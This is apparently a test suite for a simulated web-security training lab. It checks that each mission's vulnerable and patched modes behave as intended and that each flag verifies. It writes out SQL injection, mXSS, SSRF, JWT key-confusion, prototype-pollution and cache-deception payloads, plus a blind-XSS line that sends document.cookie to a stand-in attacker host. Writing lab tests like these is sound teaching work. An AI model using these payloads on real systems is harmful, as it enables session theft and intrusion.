// LAB Gelombang G3a (Aris perintahkan G3 2026-12-16): 12 misi frontier
// separuh pertama dari 35 model G3 — kedua jalur + ditambal per misi,
// validator semua misi, reset persis. Model jujur: mXSS/JWT/race/SSTI/
// cache adalah model deterministik yang dinyatakan terbuka.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import sqlite3InitModule from '@sqlite.org/sqlite-wasm';
import { officialAdapter } from '../src/lib/lab/sqlite-adapter.ts';
import { VirtualWorld, SEED_SQL } from '../src/lib/lab/world.ts';
import { runCommand } from '../src/lib/lab/terminal.ts';
import { validateMission, verifyFlag } from '../src/lib/lab/mission.ts';
import { SEMUA_MISI } from '../src/lib/lab/misi.ts';
import { jumlahToolKategori } from './helpers/aritmetika.mjs';

const sqlite3 = await sqlite3InitModule();
const newWorld = (cfg) => { const db = officialAdapter(sqlite3); db.exec(SEED_SQL); return new VirtualWorld(db, cfg); };
const get = (w, url, cookies, headers) => w.handle({ method: 'GET', url, cookies, headers });
const post = (w, url, body, cookies, headers) => w.handle({ method: 'POST', url, body, cookies, headers });
const B = 'http://wirasekara.local';
const loginSari = (w) => post(w, B + '/login', 'email=sari@mail.local&sandi=kopi123').setCookies;

test('validator: semua misi lolos; G3a terdaftar', () => {
  for (const m of SEMUA_MISI) assert.deepEqual(validateMission(m), [], m.slug);
  assert.equal(SEMUA_MISI.length, jumlahToolKategori('Lab Keamanan'), 'misi lab = tool kategori Lab Keamanan (dinamis)');
});

test('second-order: simpan aman, laporan meledak jalur OR', async () => {
  const w = newWorld(); const ck = loginSari(w);
  const simpan = post(w, B + '/profil-nama', "nama=" + encodeURIComponent("' OR '1'='1"), ck);
  assert.equal(simpan.status, 200);
  assert.match(simpan.body, /Tidak ada yang meledak/);
  assert.equal(w.assessment().sqliSecondOrder, false);
  const lap = get(w, B + '/admin/laporan-nama');
  assert.equal(lap.status, 200);
  assert.match(lap.body, /admin@wirasekara\.local/);
  assert.equal(w.assessment().sqliSecondOrder, true);
  assert.ok(w.assessment().flagsTerbuka.includes('FTK{sqli_second_order_laporan_admin}'));
  const m = SEMUA_MISI.find((x) => x.slug === 'lab-sqli-second-order');
  assert.equal(await verifyFlag('FTK{sqli_second_order_laporan_admin}', m.flagHash), true);
});

test('second-order jalur UNION + error uji + WAF menutup UNION saat bising', () => {
  const w = newWorld(); const ck = loginSari(w);
  post(w, B + '/profil-nama', 'nama=' + encodeURIComponent("Sari'"), ck);
  assert.equal(get(w, B + '/admin/laporan-nama').status, 500); // error = payload mencapai query
  post(w, B + '/profil-nama', 'nama=' + encodeURIComponent("' UNION SELECT email,sandi,catatan FROM pengguna--"), ck);
  const lap = get(w, B + '/admin/laporan-nama');
  assert.match(lap.body, /sandi-admin-rahasia/);
  assert.equal(w.assessment().sqliSecondOrder, true);
  // Bising dulu -> WAF menutup UNION, jalur OR tetap sah.
  const w2 = newWorld(); const ck2 = loginSari(w2);
  for (let i = 0; i < 3; i++) { post(w2, B + '/profil-nama', 'nama=' + encodeURIComponent("x'"), ck2); get(w2, B + '/admin/laporan-nama'); }
  assert.ok(w2.assessment().kewaspadaan >= 1);
  post(w2, B + '/profil-nama', 'nama=' + encodeURIComponent("' UNION SELECT email,sandi,catatan FROM pengguna--"), ck2);
  assert.equal(get(w2, B + '/admin/laporan-nama').status, 403);
  post(w2, B + '/profil-nama', 'nama=' + encodeURIComponent("' OR '1'='1"), ck2);
  assert.equal(get(w2, B + '/admin/laporan-nama').status, 200);
  assert.equal(w2.assessment().sqliSecondOrder, true);
});

test('second-order ditambal: laporan parameterized, payload teks biasa', () => {
  const t = newWorld({ ditambal: { secondOrder: true } }); const ck = loginSari(t);
  post(t, B + '/profil-nama', 'nama=' + encodeURIComponent("' OR '1'='1"), ck);
  const lap = get(t, B + '/admin/laporan-nama');
  assert.equal(lap.status, 200);
  assert.doesNotMatch(lap.body, /budi@mail\.local/);
  assert.equal(t.assessment().sqliSecondOrder, false);
});

test('orm leaking: oracle hargaModal + regex sandi; SQL/$where jalan buntu', async () => {
  const w = newWorld();
  assert.equal(get(w, B + '/api/produk-cari?filter=' + encodeURIComponent('SELECT * FROM produk')).status, 400);
  assert.equal(get(w, B + '/api/produk-cari?filter=' + encodeURIComponent('{"$where":"1"}')).status, 400);
  const sah = get(w, B + '/api/produk-cari?filter=' + encodeURIComponent('{"kategori":"sembako"}'));
  assert.match(sah.body, /"jumlah": 5/);
  assert.equal(w.assessment().ormLeak, false);
  const bocor = get(w, B + '/api/produk-cari?filter=' + encodeURIComponent('{"hargaModal":{"$lt":20000}}'));
  assert.match(bocor.body, /"jumlah": [1-4]/);
  assert.doesNotMatch(bocor.body, /hargaModal/); // field tak ditampilkan, tetap bocor
  assert.equal(w.assessment().ormLeak, true);
  assert.ok(w.assessment().flagsTerbuka.includes('FTK{orm_filter_bocor_tanpa_sql}'));
  const w2 = newWorld();
  const sandi = get(w2, B + '/api/pelanggan-cari?filter=' + encodeURIComponent('{"sandi":{"$regex":"^kopi"}}'));
  assert.match(sandi.body, /Sari Wulandari/);
  assert.equal(w2.assessment().ormLeak, true);
  const m = SEMUA_MISI.find((x) => x.slug === 'lab-orm-filter-leaking');
  assert.equal(await verifyFlag('FTK{orm_filter_bocor_tanpa_sql}', m.flagHash), true);
});

test('orm leaking: rate limit probe tersembunyi lalu pulih; ditambal allowlist', () => {
  const w = newWorld();
  let kena429 = false;
  for (let i = 0; i < 16; i++) {
    const r = get(w, B + '/api/produk-cari?filter=' + encodeURIComponent('{"hargaModal":{"$lt":' + (10000 + i) + '}}'));
    if (r.status === 429) kena429 = true;
  }
  assert.ok(kena429);
  for (let i = 0; i < 12; i++) get(w, B + '/');
  assert.equal(get(w, B + '/api/produk-cari?filter=' + encodeURIComponent('{"hargaModal":{"$lt":20000}}')).status, 200);
  const t = newWorld({ ditambal: { orm: true } });
  assert.equal(get(t, B + '/api/produk-cari?filter=' + encodeURIComponent('{"hargaModal":{"$lt":20000}}')).status, 400);
  assert.equal(get(t, B + '/api/pelanggan-cari?filter=' + encodeURIComponent('{"sandi":{"$regex":"^kopi"}}')).status, 400);
  assert.equal(get(t, B + '/api/produk-cari?filter=' + encodeURIComponent('{"kategori":"sembako"}')).status, 200);
  assert.equal(t.assessment().ormLeak, false);
});

test('xss blind: tanpa callback tak terbukti; callback mencatat hit + rantai sesi', async () => {
  const w = newWorld();
  post(w, B + '/lapor-bug', 'nama=Siswa&isi=' + encodeURIComponent('<script>alert(1)</script>'));
  for (let i = 0; i < 4; i++) get(w, B + '/');
  assert.match(get(w, B + '/callback-saya').body, /Belum ada hit/);
  assert.equal(w.assessment().xssBlind, false);
  post(w, B + '/lapor-bug', 'nama=Siswa&isi=' + encodeURIComponent("<script>fetch('http://penyerang.local/callback?c='+document.cookie)</script>"));
  for (let i = 0; i < 4; i++) get(w, B + '/');
  const cb = get(w, B + '/callback-saya');
  assert.match(cb.body, /xss-blind/);
  assert.match(cb.body, /sesi=([A-Za-z0-9-]+)/);
  assert.equal(w.assessment().xssBlind, true);
  assert.ok(w.assessment().flagsTerbuka.includes('FTK{xss_blind_callback_admin}'));
  const token = cb.body.match(/sesi=([A-Za-z0-9-]+)/)[1];
  const profil = get(w, B + '/profil', { sesi: token });
  assert.match(profil.body, /admin@wirasekara\.local/);
  assert.equal(w.assessment().xssBlindSesi, true);
  const m = SEMUA_MISI.find((x) => x.slug === 'lab-xss-blind');
  assert.equal(await verifyFlag('FTK{xss_blind_callback_admin}', m.flagHash), true);
});

test('xss blind jalur img + field nama; ditambal callback diam', () => {
  const w = newWorld();
  post(w, B + '/lapor-bug', 'nama=' + encodeURIComponent('<img src=x onerror="fetch(\'http://penyerang.local/callback\')">') + '&isi=halo');
  for (let i = 0; i < 4; i++) get(w, B + '/');
  assert.equal(w.assessment().xssBlind, true);
  const t = newWorld({ ditambal: { xssBlind: true } });
  post(t, B + '/lapor-bug', 'nama=Siswa&isi=' + encodeURIComponent("<script>fetch('http://penyerang.local/callback')</script>"));
  for (let i = 0; i < 4; i++) get(t, B + '/');
  assert.match(get(t, B + '/callback-saya').body, /Belum ada hit/);
  assert.equal(t.assessment().xssBlind, false);
});

test('mxss: polos dibuang sanitizer; mutasi math + svg menyala; ditambal inert', async () => {
  const w = newWorld();
  const polos = post(w, B + '/komentar', 'nama=Siswa&isi=' + encodeURIComponent('<img src=x onerror=alert(1)>'));
  assert.doesNotMatch(polos.body, /onerror=alert/);
  assert.equal(get(w, B + '/komentar-produk').status, 200);
  assert.equal(w.assessment().mxss, false);
  const payload = '<math><mtext><table><mglyph><style><!--</style><img title="--><img src=1 onerror=alert(1)>';
  // Bentuk kanonik keluarga mXSS: img onerror sesudah penutup komentar style.
  const kanonik = '<math><mtext><mglyph><style><!-- --><img src=1 onerror=alert(1)></style></mglyph></mtext></math>';
  post(w, B + '/komentar', 'nama=Siswa&isi=' + encodeURIComponent(kanonik));
  const publik = get(w, B + '/komentar-produk');
  assert.match(publik.body, /onerror="alert\('mxss-mutasi-parser'\)"/);
  assert.equal(w.assessment().mxss, true);
  assert.ok(w.assessment().flagsTerbuka.includes('FTK{mxss_parser_differential}'));
  const w2 = newWorld();
  post(w2, B + '/komentar', 'nama=Siswa&isi=' + encodeURIComponent('<svg><foreignObject><math><mtext><mglyph><style><!-- --><img src=1 onerror=alert(2)>'));
  get(w2, B + '/komentar-produk');
  assert.equal(w2.assessment().mxss, true);
  const t = newWorld({ ditambal: { mxss: true } });
  post(t, B + '/komentar', 'nama=Siswa&isi=' + encodeURIComponent(kanonik));
  assert.doesNotMatch(get(t, B + '/komentar-produk').body, /mxss-mutasi-parser/);
  assert.equal(t.assessment().mxss, false);
  const m = SEMUA_MISI.find((x) => x.slug === 'lab-xss-mxss');
  assert.equal(await verifyFlag('FTK{mxss_parser_differential}', m.flagHash), true);
  void payload;
});

test('reset persis G3a unit 1: sidik dunia baru identik', () => {
  assert.equal(newWorld().fingerprint(), newWorld().fingerprint());
});

test('mfa bypass jalur urutan: sesi pending langsung profil; tebakan OTP terkunci', async () => {
  const w = newWorld();
  assert.equal(post(w, B + '/masuk-otp', 'email=budi@mail.local&sandi=salah').status, 401);
  const langkah1 = post(w, B + '/masuk-otp', 'email=budi@mail.local&sandi=budi2026');
  assert.equal(langkah1.status, 200);
  const pending = langkah1.setCookies.sesiPending;
  assert.ok(pending);
  for (let i = 0; i < 6; i++) post(w, B + '/masuk-otp/verifikasi', 'otp=000000', { sesiPending: pending });
  assert.equal(post(w, B + '/masuk-otp/verifikasi', 'otp=111111', { sesiPending: pending }).status, 429);
  const profil = get(w, B + '/profil-otp', { sesiPending: pending });
  assert.equal(profil.status, 200);
  assert.match(profil.body, /GUDANG-BUDI-88/);
  assert.equal(w.assessment().mfaBypass, true);
  assert.ok(w.assessment().flagsTerbuka.includes('FTK{mfa_bypass_urutan_request}'));
  const m = SEMUA_MISI.find((x) => x.slug === 'lab-mfa-bypass');
  assert.equal(await verifyFlag('FTK{mfa_bypass_urutan_request}', m.flagHash), true);
});

test('mfa bypass jalur OTP kosong; ditambal pending + kosong ditolak', () => {
  const w = newWorld();
  const pending = post(w, B + '/masuk-otp', 'email=budi@mail.local&sandi=budi2026').setCookies.sesiPending;
  const verif = post(w, B + '/masuk-otp/verifikasi', '', { sesiPending: pending });
  assert.equal(verif.status, 200);
  assert.ok(verif.setCookies.sesi);
  assert.equal(w.assessment().mfaBypass, true);
  const t = newWorld({ ditambal: { mfa: true } });
  const pendingT = post(t, B + '/masuk-otp', 'email=budi@mail.local&sandi=budi2026').setCookies.sesiPending;
  assert.equal(get(t, B + '/profil-otp', { sesiPending: pendingT }).status, 403);
  assert.equal(post(t, B + '/masuk-otp/verifikasi', '', { sesiPending: pendingT }).status, 401);
  assert.equal(t.assessment().mfaBypass, false);
});

test('csrf lanjutan: SameSite menghentikan lintas situs; override + blog same-site lolos', async () => {
  const w = newWorld(); const ck = loginSari(w);
  assert.match(get(w, B + '/pengaturan-akun', ck).body, /SameSite=Lax/);
  const lintas = post(w, B + '/ubah-telepon', 'telepon=0812-X&token=asal', ck, { origin: 'https://penyerang.example' });
  assert.equal(lintas.status, 401); // cookie Lax tak ikut POST lintas situs
  assert.equal(get(w, B + '/ubah-telepon?telepon=0812-X', ck).status, 405);
  assert.equal(w.assessment().csrfLanjutan, false);
  const override = get(w, B + '/ubah-telepon?_method=POST&telepon=0812-PENYERANG', ck);
  assert.equal(override.status, 200);
  assert.match(override.body, /0812-PENYERANG/);
  assert.equal(w.assessment().csrfLanjutan, true);
  assert.ok(w.assessment().flagsTerbuka.includes('FTK{csrf_token_tidak_divalidasi}'));
  const w2 = newWorld();
  assert.match(get(w2, B + '/blog-penyerang').body, /0812-PENYERANG/);
  assert.equal(w2.assessment().csrfLanjutan, true);
  const m = SEMUA_MISI.find((x) => x.slug === 'lab-csrf-lanjutan');
  assert.equal(await verifyFlag('FTK{csrf_token_tidak_divalidasi}', m.flagHash), true);
});

test('csrf lanjutan ditambal: token divalidasi, override + blog ditolak', () => {
  const t = newWorld({ ditambal: { csrfLanjutan: true } }); const ck = loginSari(t);
  assert.equal(get(t, B + '/ubah-telepon?_method=POST&telepon=0812-X', ck).status, 405);
  assert.equal(post(t, B + '/ubah-telepon', 'telepon=0812-X&token=asal', ck, { origin: 'https://blog.wirasekara.local' }).status, 403);
  assert.match(get(t, B + '/blog-penyerang').body, /tetap 0812-3456-7890/);
  const sah = post(t, B + '/ubah-telepon', 'telepon=0813-BARU&token=csrf-' + ck.sesi, ck);
  assert.equal(sah.status, 200);
  assert.equal(t.assessment().csrfLanjutan, false);
});

test('ssrf blind: oracle waktu + callback + rantai aksi internal', async () => {
  const w = newWorld();
  const mati = get(w, B + '/cek-url?url=' + encodeURIComponent('http://tidak-ada.example/'));
  assert.equal(mati.status, 200);
  assert.doesNotMatch(mati.body, /internal/);
  assert.equal(get(w, B + '/cek-url?url=' + encodeURIComponent('http://localhost/admin')).status, 403);
  assert.equal(get(w, 'http://admin.internal.local/').status, 403); // langsung tak terjangkau
  const internal = get(w, B + '/cek-url?url=' + encodeURIComponent('http://admin.internal.local/'));
  assert.ok(internal.ms > mati.ms * 5, `oracle waktu ${internal.ms} vs ${mati.ms}`);
  assert.equal(w.assessment().ssrfBlind, true);
  get(w, B + '/cek-url?url=' + encodeURIComponent('http://penyerang.local/callback?x=1'));
  assert.match(get(w, B + '/callback-saya').body, /ssrf-blind/);
  get(w, B + '/cek-url?url=' + encodeURIComponent('http://admin.internal.local/aksi/reset-cache'));
  assert.equal(w.assessment().ssrfBlindDalam, true);
  assert.match(get(w, B + '/status-toko').body, /direset/);
  assert.ok(w.assessment().flagsTerbuka.includes('FTK{ssrf_blind_oracle_callback}'));
  const m = SEMUA_MISI.find((x) => x.slug === 'lab-ssrf-blind');
  assert.equal(await verifyFlag('FTK{ssrf_blind_oracle_callback}', m.flagHash), true);
});

test('ssrf blind ditambal: allowlist menolak internal + callback', () => {
  const t = newWorld({ ditambal: { ssrfBlind: true } });
  assert.equal(get(t, B + '/cek-url?url=' + encodeURIComponent('http://admin.internal.local/')).status, 403);
  assert.equal(get(t, B + '/cek-url?url=' + encodeURIComponent('http://penyerang.local/callback')).status, 403);
  assert.equal(get(t, B + '/cek-url?url=' + encodeURIComponent('https://pemasok.wirasekara.local/katalog')).status, 200);
  assert.match(get(t, B + '/callback-saya').body, /Belum ada hit/);
  assert.equal(t.assessment().ssrfBlind, false);
});

test('jwt confusion: none/secret lama ditolak; HS256 kunci publik diterima', async () => {
  const w = newWorld();
  assert.match(get(w, B + '/token-rs256').body, /RS256/);
  const jwks = get(w, B + '/.well-known/jwks.json');
  const kunciPublik = jwks.body.match(/KUNCI-PUBLIK-[A-Z0-9-]+/)[0];
  const none = runCommand(w, `jwt-sign none '{"sub":"sari@mail.local","peran":"admin"}'`, []).lines[0];
  assert.equal(get(w, B + '/api/admin-jwt2', undefined, { authorization: 'Bearer ' + none }).status, 401);
  const lama = runCommand(w, `jwt-sign toko123 '{"sub":"sari@mail.local","peran":"admin"}'`, []).lines[0];
  assert.equal(get(w, B + '/api/admin-jwt2', undefined, { authorization: 'Bearer ' + lama }).status, 401);
  const palsu = runCommand(w, `jwt-sign ${kunciPublik} '{"sub":"sari@mail.local","peran":"admin"}'`, []).lines[0];
  const r = get(w, B + '/api/admin-jwt2', undefined, { authorization: 'Bearer ' + palsu });
  assert.equal(r.status, 200);
  assert.equal(w.assessment().jwtConfusion, true);
  assert.ok(w.assessment().flagsTerbuka.includes('FTK{jwt_rs256_hs256_kunci_publik}'));
  const m = SEMUA_MISI.find((x) => x.slug === 'lab-jwt-kebingungan-kunci');
  assert.equal(await verifyFlag('FTK{jwt_rs256_hs256_kunci_publik}', m.flagHash), true);
});

test('jwt confusion ditambal: hanya RS256; token sah pelanggan tetap 403 peran', () => {
  const t = newWorld({ ditambal: { jwtConfusion: true } });
  const kunciPublik = get(t, B + '/.well-known/jwks.json').body.match(/KUNCI-PUBLIK-[A-Z0-9-]+/)[0];
  const palsu = runCommand(t, `jwt-sign ${kunciPublik} '{"sub":"sari@mail.local","peran":"admin"}'`, []).lines[0];
  assert.equal(get(t, B + '/api/admin-jwt2', undefined, { authorization: 'Bearer ' + palsu }).status, 401);
  const sah = get(t, B + '/token-rs256').body.match(/eyJ[A-Za-z0-9_.-]+/)[0];
  assert.equal(get(t, B + '/api/admin-jwt2', undefined, { authorization: 'Bearer ' + sah }).status, 403);
  assert.equal(t.assessment().jwtConfusion, false);
});

test('race voucher: berurutan ditolak, paralel berlipat, anti-fraud batch besar', async () => {
  const w = newWorld(); const ck = loginSari(w);
  assert.match(get(w, B + '/voucher', ck).body, /belum terpakai/);
  assert.equal(post(w, B + '/voucher/tukar', 'kode=PALSU', ck).status, 400);
  assert.equal(post(w, B + '/voucher/tukar', 'kode=HEMAT50', ck).status, 200);
  assert.equal(post(w, B + '/voucher/tukar', 'kode=HEMAT50', ck).status, 409);
  assert.equal(w.assessment().raceVoucher, false);
  const w2 = newWorld(); const ck2 = loginSari(w2);
  const hasil = w2.handleParallel({ method: 'POST', url: B + '/voucher/tukar', body: 'kode=HEMAT50', cookies: ck2 }, 5);
  assert.deepEqual(hasil.map((r) => r.status), [200, 200, 200, 200, 200]);
  assert.match(get(w2, B + '/voucher', ck2).body, /Rp300\.000/);
  assert.equal(w2.assessment().raceVoucher, true);
  assert.ok(w2.assessment().flagsTerbuka.includes('FTK{race_voucher_sekali_pakai}'));
  const sesudah = w2.handleParallel({ method: 'POST', url: B + '/voucher/tukar', body: 'kode=HEMAT50', cookies: ck2 }, 3);
  assert.deepEqual(sesudah.map((r) => r.status), [409, 409, 409]);
  const w3 = newWorld(); const ck3 = loginSari(w3);
  assert.equal(w3.handleParallel({ method: 'POST', url: B + '/voucher/tukar', body: 'kode=HEMAT50', cookies: ck3 }, 20)[0].status, 429);
  const term = runCommand(newWorld(), 'help', []);
  assert.match(term.lines.join('\n'), /--paralel/);
  const m = SEMUA_MISI.find((x) => x.slug === 'lab-race-voucher');
  assert.equal(await verifyFlag('FTK{race_voucher_sekali_pakai}', m.flagHash), true);
});

test('race voucher ditambal: paralel tepat satu menang', () => {
  const t = newWorld({ ditambal: { race: true } }); const ck = loginSari(t);
  const hasil = t.handleParallel({ method: 'POST', url: B + '/voucher/tukar', body: 'kode=HEMAT50', cookies: ck }, 5);
  assert.deepEqual(hasil.map((r) => r.status), [200, 409, 409, 409, 409]);
  assert.match(get(t, B + '/voucher', ck).body, /Rp100\.000/);
  assert.equal(t.assessment().raceVoucher, false);
});

test('ssti: aritmetika + error bocor + alias pengaturan/pengguna; filter/sandbox buntu', async () => {
  const w = newWorld();
  assert.match(get(w, B + '/salam-template?nama=' + encodeURIComponent('{{7*7}}')).body, /Halo, 49/);
  const err = get(w, B + '/salam-template?nama=' + encodeURIComponent('{{7*}}'));
  assert.equal(err.status, 500);
  assert.match(err.body, /pengaturan, pengguna/);
  assert.equal(get(w, B + '/salam-template?nama=' + encodeURIComponent('{{config.kunci}}')).status, 403);
  assert.equal(get(w, B + '/salam-template?nama=' + encodeURIComponent("{{''.__class__}}")).status, 403);
  assert.equal(w.assessment().ssti, false);
  const bocor = get(w, B + '/salam-template?nama=' + encodeURIComponent('{{pengaturan.kunci}}'));
  assert.match(bocor.body, /KUNCI-TEMPLATE-RAHASIA/);
  assert.equal(w.assessment().ssti, true);
  assert.ok(w.assessment().flagsTerbuka.includes('FTK{ssti_error_template_bocor}'));
  const w2 = newWorld();
  assert.match(get(w2, B + '/salam-template?nama=' + encodeURIComponent('{{pengguna.sandi}}')).body, /sandi-admin-rahasia/);
  assert.equal(w2.assessment().ssti, true);
  const m = SEMUA_MISI.find((x) => x.slug === 'lab-ssti');
  assert.equal(await verifyFlag('FTK{ssti_error_template_bocor}', m.flagHash), true);
});

test('ssti ditambal: ekspresi literal, error tidak bocor', () => {
  const t = newWorld({ ditambal: { ssti: true } });
  const r = get(t, B + '/salam-template?nama=' + encodeURIComponent('{{pengaturan.kunci}}'));
  assert.equal(r.status, 200);
  assert.doesNotMatch(r.body, /KUNCI-TEMPLATE-RAHASIA/);
  assert.equal(t.assessment().ssti, false);
});

test('ssti aritmetika: evaluator aman (precedence/kurung/unary/desimal), rusak & bagi nol -> error template', () => {
  // CSP worker memblokir Function()/eval, jadi aritmetika SSTI wajib
  // parser buatan sendiri — bukan Function yang jatuh ke templateError.
  const w = newWorld();
  const salam = (expr) => get(w, B + '/salam-template?nama=' + encodeURIComponent(`{{${expr}}}`));
  assert.match(salam('7*7').body, /Halo, 49/);
  assert.match(salam('2+3*4').body, /Halo, 14/, 'precedence * di atas +');
  assert.match(salam('(2+3)*4').body, /Halo, 20/, 'kurung mengalahkan precedence');
  assert.match(salam('-3+10/4').body, /Halo, -0\.5/, 'unary minus + pembagian desimal');
  assert.match(salam('1.5+1.5').body, /Halo, 3/);
  assert.match(salam('.5*2').body, /Halo, 1/);
  assert.match(salam(' 7 * ( 2 + 1 ) ').body, /Halo, 21/, 'spasi diabaikan');
  for (const rusak of ['7+', '7*', '(7*7', '7 7', '7/0', '0/0', '()', '7..5', '']) {
    const r = salam(rusak);
    assert.equal(r.status, 500, `{{${rusak}}} harus error template`);
    assert.match(r.body, /Galat template|ekspresi tidak sah/);
  }
  const sumber = readFileSync(new URL('../src/lib/lab/world.ts', import.meta.url), 'utf8');
  assert.doesNotMatch(sumber, /\bFunction\s*\(|\beval\s*\(/, 'world.ts tidak boleh memakai Function/eval (CSP worker)');
});

test('proto pollution: polusi tanpa gadget vs gadget diskon/fitur; isAdmin buntu', async () => {
  const w = newWorld();
  post(w, B + '/api/preferensi', '{"tema":"gelap"}');
  assert.equal(w.assessment().protoPollution, false);
  post(w, B + '/api/preferensi', '{"__proto__":{"polluted":"ya","isAdmin":true}}');
  assert.equal(w.assessment().protoPollution, true);
  assert.equal(w.assessment().protoGadget, false);
  assert.match(get(w, B + '/harga-diskon').body, /diskon preferensi 0%/);
  assert.equal(get(w, B + '/admin/laporan').status, 401); // isAdmin tercemar tak berpengaruh
  post(w, B + '/api/preferensi', '{"__proto__":{"diskonPersen":90}}');
  const harga = get(w, B + '/harga-diskon');
  assert.match(harga.body, /Rp4\.800/);
  assert.equal(w.assessment().protoGadget, true);
  assert.ok(w.assessment().flagsTerbuka.includes('FTK{prototype_pollution_gadget_diskon}'));
  const w2 = newWorld(); // reset membersihkan prototype
  assert.equal({}.diskonPersen, undefined);
  post(w2, B + '/api/preferensi', '{"constructor":{"prototype":{"fiturAdmin":true}}}');
  assert.equal(get(w2, B + '/panel-fitur').status, 200);
  assert.equal(w2.assessment().protoGadget, true);
  const m = SEMUA_MISI.find((x) => x.slug === 'lab-prototype-pollution');
  assert.equal(await verifyFlag('FTK{prototype_pollution_gadget_diskon}', m.flagHash), true);
});

test('proto ditambal: kunci berbahaya ditolak, gadget normal', () => {
  const t = newWorld({ ditambal: { proto: true } });
  assert.equal({}.fiturAdmin, undefined); // konstruktor membersihkan
  assert.equal(post(t, B + '/api/preferensi', '{"__proto__":{"diskonPersen":90}}').status, 400);
  assert.match(get(t, B + '/harga-diskon').body, /diskon preferensi 0%/);
  assert.equal(get(t, B + '/panel-fitur').status, 403);
  assert.equal(t.assessment().protoPollution, false);
  assert.equal(t.assessment().protoGadget, false);
});

test('cache deception: MISS korban lalu HIT tanpa sesi; jalan buntu ekstensi', async () => {
  const w = newWorld(); const ck = loginSari(w);
  assert.equal(get(w, B + '/akun/profil.css').status, 401); // belum terisi
  assert.equal(get(w, B + '/akun/profil.html', ck).status, 404);
  const polos = get(w, B + '/akun/profil', ck);
  assert.equal(polos.headers['x-cache'], 'BYPASS');
  assert.match(polos.headers['cache-control'], /no-store/);
  const isi = get(w, B + '/akun/profil.css', ck);
  assert.equal(isi.headers['x-cache'], 'MISS');
  const panen = get(w, B + '/akun/profil.css');
  assert.equal(panen.status, 200);
  assert.equal(panen.headers['x-cache'], 'HIT');
  assert.match(panen.body, /AKUN-SARI-TOKEN-RAHASIA/);
  assert.equal(w.assessment().cacheDeception, true);
  assert.ok(w.assessment().flagsTerbuka.includes('FTK{cache_deception_halaman_privat}'));
  const w2 = newWorld(); const ck2 = loginSari(w2);
  get(w2, B + '/akun/profil.js', ck2);
  assert.equal(get(w2, B + '/akun/profil.js').headers['x-cache'], 'HIT');
  assert.equal(w2.assessment().cacheDeception, true);
  const m = SEMUA_MISI.find((x) => x.slug === 'lab-cache-deception');
  assert.equal(await verifyFlag('FTK{cache_deception_halaman_privat}', m.flagHash), true);
});

test('cache ditambal: ekstensi akun ditolak, tanpa sesi 401', () => {
  const t = newWorld({ ditambal: { cache: true } }); const ck = loginSari(t);
  assert.equal(get(t, B + '/akun/profil.css', ck).status, 404);
  assert.equal(get(t, B + '/akun/profil.css').status, 404);
  assert.equal(get(t, B + '/akun/profil').status, 401);
  assert.equal(get(t, B + '/akun/profil', ck).status, 200);
  assert.equal(t.assessment().cacheDeception, false);
});
